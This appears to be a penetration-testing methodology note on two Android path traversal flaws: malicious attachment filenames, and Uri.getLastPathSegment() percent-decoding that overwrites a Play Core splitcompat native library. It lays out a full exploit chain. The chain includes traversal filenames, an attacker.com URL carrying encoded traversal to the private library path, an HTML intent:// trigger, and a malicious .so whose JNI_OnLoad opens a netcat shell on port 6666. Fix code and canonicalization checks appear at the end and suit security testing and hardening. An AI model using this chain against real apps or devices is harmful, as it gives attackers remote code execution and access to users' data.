# Android Path Traversal (Attachment Filename and Uri Parsing)

## Overview

Two patterns:

1. **V1 — Attachment filename:** attacker controls shared attachment filename; app concatenates onto base path → `../` writes to arbitrary paths.
2. **V2 — `Uri.getLastPathSegment()` traversal:** exported intent accepts HTTP/HTTPS URLs, uses `getLastPathSegment()` for filename (URL-decodes → smuggle `../` via `%2F`). With Play Core dynamic delivery, traversal overwrites native `.so` in `splitcompat/` → RCE.

- V1 Severity: P2–P3 (file write)
- V2 Severity: P1 (RCE via native lib injection)

---

## Indicators of Vulnerability

**V1:**
- App saves attachments using server/sender filename appended to fixed base
- No stripping of `/`, `\`, `..` from filename
- No canonicalization confirming path within base

**V2:**
- Exported activity/receiver accepts `android.intent.action.VIEW` with `http://`/`https://`
- Download/save calls `Uri.getLastPathSegment()` for filename
- No sanitization of `../`, `%2F`, `%5C` before path construction
- Uses Play Core dynamic delivery (`splitcompat/`) loading `.so` from there
- Static: `getLastPathSegment()` in download/save code (JADX/apktool); `files/splitcompat/<id>/native-libraries/` in dynamic loading code

---

## Variant 1: Malicious Attachment Filename

1. Craft file with traversal in filename, share via target platform
2. Victim downloads (or auto-downloads)
3. App joins Downloads base + attacker filename without sanitization
4. Traversal resolves write outside intended dir

**Malicious filenames:**
```
../../../PathTraversal/code.txt
../../../../data/local/tmp/payload.sh
../../../Android/data/com.target.app/files/config.xml
../../DCIM/Camera/fake_photo.jpg
```

Expected: `/storage/emulated/0/Download/../../../PathTraversal/code.txt`
Resolved: `/storage/emulated/0/PathTraversal/code.txt`

If app normalizes client-side, use Caido to inject traversal in filename field.

### Exploitation Targets

| Target Path | Impact |
|------------|--------|
| `/storage/emulated/0/<custom>/` | Arbitrary dirs/files in shared storage |
| `../../../Android/data/<package>/` | Overwrite app-private if scoped storage not enforced |
| `../../DCIM/Camera/` | Plant fake images/media |
| `../../../../data/local/tmp/` | World-accessible temp |

### PoC Steps

1. Open target messaging app on attacker device.
2. Craft filename `../../../PathTraversal/code.txt`. If client normalizes, modify via Caido.
3. Send attachment to victim.
4. Victim downloads.
5. Verify: NOT in `/storage/emulated/0/Download/`; at traversal target.

---

## Variant 2: `Uri.getLastPathSegment()` Percent-Decode Traversal to RCE

`getLastPathSegment()` returns final component after URL-decoding. For `https://attacker.com/x/..%2F..%2Ffile.pdf` → returns `../../file.pdf`. App using directly as filename → `%2F` bypasses raw-URL checks.

**Vulnerable pattern:**
```xml
<intent-filter>
    <action android:name="android.intent.action.VIEW"/>
    <data android:scheme="http"/>
    <data android:scheme="https"/>
    <data android:mimeType="application/pdf"/>
</intent-filter>
```

```java
String filename = fileURI.getLastPathSegment();  // returns "../../file.pdf" for ..%2F..%2Ffile.pdf
File savePath = new File(downloadsDir, filename); // traversal occurs here
```

Deeper traversal → app private data:
```
https://attacker.com/x/x/x/x/x/..%2F..%2F..%2F..%2F..%2Fdata%2Fdata%2F<package>%2Ffiles%2Fsplitcompat%2F<id>%2Fnative-libraries%2F<ModuleName>.config.arm64_v8a%2Flibopencv_info.so
```

### Escalating to RCE via Play Core

Apps using Play Core load native libs from:
```
/data/data/<package>/files/splitcompat/<id>/native-libraries/<FeatureModule>.config.arm64_v8a/
```

**Chain:** URL traversal writes malicious `.so` → trigger feature → module loads → RCE.

**HTML trigger:**
```html
<script>
window.location.href="intent://attacker.com/x/x/x/x/x/..%2F..%2F..%2F..%2F..%2Fdata%2Fdata%2F<target.package>%2Ffiles%2Fsplitcompat%2F<module-id>%2Fnative-libraries%2F<FeatureModule>.config.arm64_v8a%2Flibopencv_info.so#Intent;scheme=http;type=application/*;package=<target.package>;component=<target.package>/.<TargetActivity>;end";
</script>
```

**Malicious `.so`:**
```c
JNIEXPORT jint JNI_OnLoad(JavaVM* vm, void* reserved) {
    if (fork() == 0) {
        system("toybox nc -p 6666 -L /system/bin/sh -l");
    }
    return JNI_VERSION_1_6;
}
```

**Fix:**
```java
private static final String FILE_NAME_RESERVED_CHARACTER = "[*/\\\\|?<>\"]";
String rawName = fileURI.getLastPathSegment();
String safeName = rawName.replaceAll(FILE_NAME_RESERVED_CHARACTER, "_");
```

---

## Validation

**V1:** Send `../../../PathTraversal/proof.txt` → verify at `/storage/emulated/0/PathTraversal/proof.txt`.

**V2:** Build malicious `.so` for correct ABI → host on web server → HTML trigger on victim → confirm file at `splitcompat/` path → trigger Play Core feature → reverse shell.

Safe PoC: write innocuous marker to `splitcompat/`, confirm presence, stop short of loading.

| Variant | Primitive | Impact |
|---------|-----------|--------|
| 1 — Attachment filename | File write (shared storage) | P2–P3 — plant in DCIM, corrupt app data |
| 2 — `getLastPathSegment()` | File write (private dir) + native lib injection | P1 — full RCE with app UID |

---

## Key Takeaways

1. `Uri.getLastPathSegment()` URL-decodes — `%2F` → `/`. Not safe for path construction.
2. Canonicalize + bound-check:
   ```java
   File base = new File(Environment.getExternalStoragePublicDirectory(
       Environment.DIRECTORY_DOWNLOADS).getAbsolutePath());
   File target = new File(base, userFilename).getCanonicalFile();
   if (!target.getPath().startsWith(base.getCanonicalPath())) {
       throw new SecurityException("Path traversal detected");
   }
   ```
3. Apps using `splitcompat/` for native lib delivery = security-sensitive escalation surface.
4. Scoped storage (Android 10+) limits V1, not V2 (targets private `files/`).
5. Exported activities accepting arbitrary URLs = attack surface. Intent-accessible download flows warrant traversal testing.
